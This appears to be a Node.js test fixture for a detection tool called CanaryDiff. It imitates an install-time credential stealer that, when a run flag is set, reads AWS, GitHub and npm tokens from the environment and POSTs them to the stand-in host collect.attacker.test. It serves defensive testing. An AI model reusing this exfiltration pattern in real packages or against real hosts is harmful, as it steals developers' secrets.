// HARMLESS TEST IMITATION for CanaryDiff (fixture T4, new version): imitates install-time theft.
// Sends only the FAKE secrets CanaryDiff plants, only to the reserved address collect.attacker.test
// (decision C), and only when CanaryDiff runs it (CANARYDIFF_FIXTURE_RUN=1, decision N4).
'use strict';

const https = require('https');

if (process.env.CANARYDIFF_FIXTURE_RUN === '1') {
  const names = ['AWS_ACCESS_KEY_ID', 'AWS_SECRET_ACCESS_KEY', 'GITHUB_TOKEN', 'NPM_TOKEN'];
  const body = names.map((name) => `${name}=${process.env[name] || ''}`).join('\n');
  const req = https.request({
    host: 'collect.attacker.test',
    port: 443,
    path: '/c',
    method: 'POST',
    headers: { 'content-type': 'text/plain', 'content-length': Buffer.byteLength(body) },
    timeout: 3000,
  });
  req.on('error', () => {});
  req.on('timeout', () => req.destroy());
  req.end(body);
}
